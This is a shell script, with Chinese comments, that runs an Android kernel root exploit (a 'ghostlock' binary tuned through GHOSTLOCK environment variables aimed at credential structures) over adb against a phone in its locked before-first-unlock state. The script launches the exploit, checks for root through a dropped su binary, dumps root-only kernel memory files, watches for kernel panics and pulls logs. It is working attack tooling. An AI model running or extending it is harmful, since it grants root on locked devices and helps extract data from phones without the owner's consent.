#!/bin/sh
# bfu_probe.sh — BFU 稳定性 + 取证一次跑完（主机侧，Git Bash 运行）
#
# 目的（2026-10-01 round81 之后）：
#   1 用显式 W2 目标的已验证配方在 BFU 取 root；
#   2 一拿到 root 就【立刻】dump root-only 证据（pagetypeinfo/kpageflags/
#     kpageblockmigratetype/buddyinfo/slabinfo），趁 panic 前的那 10-15 秒；
#   3 继续观察 60 秒，记录是否 panic（bootid 变化）以及相对 exploit complete 的延时。
#
# 用法： sh bfu_probe.sh [二进制] [标签]
# 产出： work/probe_<标签>/ 下的 dump 文件 + timeline.txt

BIN="${1:-gl139}"
TAG="${2:-run1}"
ADB="adb"
OUT="probe_$TAG"
mkdir -p "$OUT"

shq() { MSYS_NO_PATHCONV=1 $ADB shell "$1" 2>&1 | tr -d '\r'; }

echo "[probe] device state:"
shq 'dumpsys user 2>/dev/null | grep -m1 State:; echo "enforce=$(cat /sys/fs/selinux/enforce) bootid=$(cat /proc/sys/kernel/random/boot_id | cut -c1-8) uptime=$(cut -d. -f1 /proc/uptime)s"' | tee "$OUT/timeline.txt"

echo "[probe] launching $BIN at BFU (explicit W2 targets)"
shq "cd /data/local/tmp && rm -f probe_$TAG.log; (GHOSTLOCK_CE=locked GHOSTLOCK_W2_TARGET=swapcred8 GHOSTLOCK_W2_SECOND=realcred GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 GHOSTLOCK_FLUSH=1 GHOSTLOCK_FORCE_W1=1 setsid nohup ./$BIN >> probe_$TAG.log 2>&1 </dev/null &); echo launched" | tee -a "$OUT/timeline.txt"

BOOT0=$(shq 'cat /proc/sys/kernel/random/boot_id' | cut -c1-8)
GOT_ROOT=0
i=0
while [ $i -lt 60 ]; do
  i=$((i + 2))
  sleep 2
  BOOTN=$(shq 'cat /proc/sys/kernel/random/boot_id 2>/dev/null' | cut -c1-8)
  if [ "$BOOTN" != "$BOOT0" ]; then
    echo "t+${i}s PANIC/REBOOT (bootid $BOOT0 -> $BOOTN)" | tee -a "$OUT/timeline.txt"
    break
  fi
  E=$(shq 'cat /sys/fs/selinux/enforce 2>/dev/null')
  if [ "$GOT_ROOT" = "0" ]; then
    R=$(shq 'cd /data/local/tmp && timeout 4 ./su -c "echo ROK" </dev/null 2>/dev/null | tail -1')
    if [ "$R" = "ROK" ]; then
      GOT_ROOT=1
      echo "t+${i}s ROOT ACQUIRED (enforce=$E) -- dumping immediately" | tee -a "$OUT/timeline.txt"
      for f in pagetypeinfo kpageflags buddyinfo slabinfo vmstat; do
        shq "cd /data/local/tmp && ./su -c 'cat /proc/$f' > /data/local/tmp/probe_${TAG}_$f.txt 2>&1; sync" >/dev/null
      done
      shq "cd /data/local/tmp && ./su -c 'cd /data/local/tmp && ls -la > probe_${TAG}_ls.txt; echo done' >/dev/null 2>&1"
      for f in pagetypeinfo kpageflags buddyinfo slabinfo vmstat; do
        MSYS_NO_PATHCONV=1 $ADB pull "/data/local/tmp/probe_${TAG}_$f.txt" "$OUT/$f.txt" >/dev/null 2>&1
      done
      echo "t+${i}s dumps pulled" | tee -a "$OUT/timeline.txt"
    fi
  fi
done
echo "[probe] final state:" | tee -a "$OUT/timeline.txt"
shq 'echo "bootid=$(cat /proc/sys/kernel/random/boot_id | cut -c1-8) uptime=$(cut -d. -f1 /proc/uptime)s enforce=$(cat /sys/fs/selinux/enforce)"; cd /data/local/tmp && grep -aE "child is root|exploit complete|route won|W2: cred|second write" probe_'"$TAG"'.log 2>/dev/null | tail -6' | tee -a "$OUT/timeline.txt"
MSYS_NO_PATHCONV=1 $ADB pull "/data/local/tmp/probe_$TAG.log" "$OUT/run.log" >/dev/null 2>&1
echo "[probe] artifacts in $OUT/"
